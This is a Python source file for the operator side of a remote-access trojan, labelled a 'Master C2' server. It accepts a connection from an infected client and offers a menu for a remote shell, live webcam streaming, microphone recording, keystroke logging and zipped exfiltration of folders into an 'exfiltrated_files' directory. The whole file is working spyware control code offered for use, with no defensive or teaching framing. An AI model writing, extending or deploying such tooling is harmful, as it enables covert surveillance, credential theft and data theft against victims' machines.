import socket
import struct
import cv2
import numpy as np
import os
import time

# --- Configuration ---
HOST = '0.0.0.0'
PORT = 8080 
BUFFER_SIZE = 4096
SAVE_DIR_AUDIO = "received_recordings"
SAVE_DIR_FILES = "exfiltrated_files"
VIDEO_PAYLOAD_SIZE = struct.calcsize("I") # 4 bytes

def start_master_server():
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server_socket.bind((HOST, PORT))
        server_socket.listen(1)
        print(f"[*] Master C2 active. Listening on port {PORT}...")
        
        conn, addr = server_socket.accept()
        print(f"[+] Connection established from {addr}")

        while True:
            print("\n--- MASTER CONTROL MENU ---")
            print("Commands: [shell] [video] [audio] [keylog] [file] [exit]")
            mode = input("Select Mode: ").strip().lower()

            if not mode: continue
            
            try:
                conn.send(mode.encode())
            except (socket.error, BrokenPipeError):
                print("[-] Client disconnected.")
                break

            if mode == "shell":
                handle_shell_logic(conn, addr)
            elif mode == "video":
                handle_video_logic(conn)
            elif mode == "audio":
                handle_audio_logic(conn, addr)
            elif mode == "keylog":
                handle_keylog_logic(conn, addr)
            elif mode == "file":
                handle_file_logic(conn)
            elif mode == "exit":
                print("[*] Closing connection.")
                break
            else:
                print("[-] Unknown mode.")

    except Exception as e:
        print(f"[-] Server Error: {e}")
    finally:
        server_socket.close()

# --- 1. File Exfiltration (Verified ClientV2 Integration) ---
def handle_file_logic(conn):
    path_to_request = input("Enter the folder path to get FROM the client: ")
    conn.sendall(path_to_request.encode())
    
    try:
        conn.settimeout(20.0) # Allow time for client to zip large folders
        # Receive the 8-byte 'Q' header (Unsigned Long Long)
        header = conn.recv(8)
        if not header:
            print("[-] No response from client.")
            return
            
        file_size = struct.unpack("Q", header)[0]
        
        if file_size == 0:
            print("[-] Client reported path not found or zip failure.")
            return

        print(f"[*] Client sending {file_size / (1024*1024):.2f} MB...")
        
        os.makedirs(SAVE_DIR_FILES, exist_ok=True)
        save_path = os.path.join(SAVE_DIR_FILES, f"exfil_{int(time.time())}.zip")

        with open(save_path, "wb") as f:
            received_bytes = 0
            while received_bytes < file_size:
                to_read = min(16384, file_size - received_bytes)
                data = conn.recv(to_read)
                if not data: break
                f.write(data)
                received_bytes += len(data)

        print(f"[+ SUCCESS] File saved to: {os.path.abspath(save_path)}")
    except socket.timeout:
        print("[-] Error: Client timed out while processing.")
    except Exception as e:
        print(f"[-] Transfer Error: {e}")
    finally:
        conn.settimeout(None)

# --- 2. Audio Logic (Verified Automatic Record) ---
def handle_audio_logic(conn, addr):
    print(f"[*] AUDIO: Recording on {addr[0]}... type 'back' to save.")
    while True:
        cmd = input("Audio (type 'back' to stop): ").strip().lower()
        if cmd == 'back':
            conn.sendall(b"BACK")
            receive_audio_file(conn)
            break

def receive_audio_file(conn):
    try:
        # Client sends a 16-byte fixed-width string for size
        header = conn.recv(16)
        if not header: return
        file_size = int(header.decode().strip())
        
        os.makedirs(SAVE_DIR_AUDIO, exist_ok=True)
        filename = os.path.join(SAVE_DIR_AUDIO, f"audio_{int(time.time())}.wav")
        
        received = 0
        with open(filename, 'wb') as f:
            while received < file_size:
                data = conn.recv(min(BUFFER_SIZE, file_size - received))
                if not data: break
                f.write(data)
                received += len(data)
        print(f"[+] Audio saved to: {filename}")
    except Exception as e:
        print(f"[-] Audio transfer error: {e}")

# --- 3. Shell Logic ---
def handle_shell_logic(conn, addr):
    print("[*] SHELL: Type 'back' to return.")
    while True:
        command = input(f"shell@{addr[0]}:~$ ")
        if not command.strip(): continue
        conn.send(command.encode())
        if command.lower() == "back": break
        
        # 16KB buffer for command output
        result = conn.recv(16384).decode('utf-8', errors='ignore')
        print(result)

# --- 4. Video Logic ---
def handle_video_logic(conn):
    print("[!] VIDEO: Press 'q' on the pop-up window to stop.")
    data = b""
    cv2.namedWindow("Remote Stream", cv2.WINDOW_NORMAL)
    try:
        while True:
            while len(data) < VIDEO_PAYLOAD_SIZE:
                chunk = conn.recv(4096)
                if not chunk: break
                data += chunk
            if not data: break
            
            msg_size = struct.unpack("I", data[:VIDEO_PAYLOAD_SIZE])[0]
            data = data[VIDEO_PAYLOAD_SIZE:]
            
            while len(data) < msg_size:
                data += conn.recv(4096)
            
            frame_data = data[:msg_size]
            data = data[msg_size:]
            
            frame = cv2.imdecode(np.frombuffer(frame_data, np.uint8), cv2.IMREAD_COLOR)
            if frame is not None:
                cv2.imshow("Remote Stream", frame)
            
            if cv2.waitKey(1) & 0xFF == ord('q'):
                conn.send(b"STOP_VIDEO")
                break
    finally:
        cv2.destroyAllWindows()

# --- 5. Keylog Logic ---
def handle_keylog_logic(conn, addr):
    print("[*] KEYLOG: Streaming keys. Press Ctrl+C on this terminal to stop.")
    try:
        while True:
            data = conn.recv(1024)
            if not data: break
            print(data.decode('utf-8', errors='ignore'), end='', flush=True)
    except KeyboardInterrupt:
        print("\n[*] Keylog session paused.")

if __name__ == "__main__":
    start_master_server()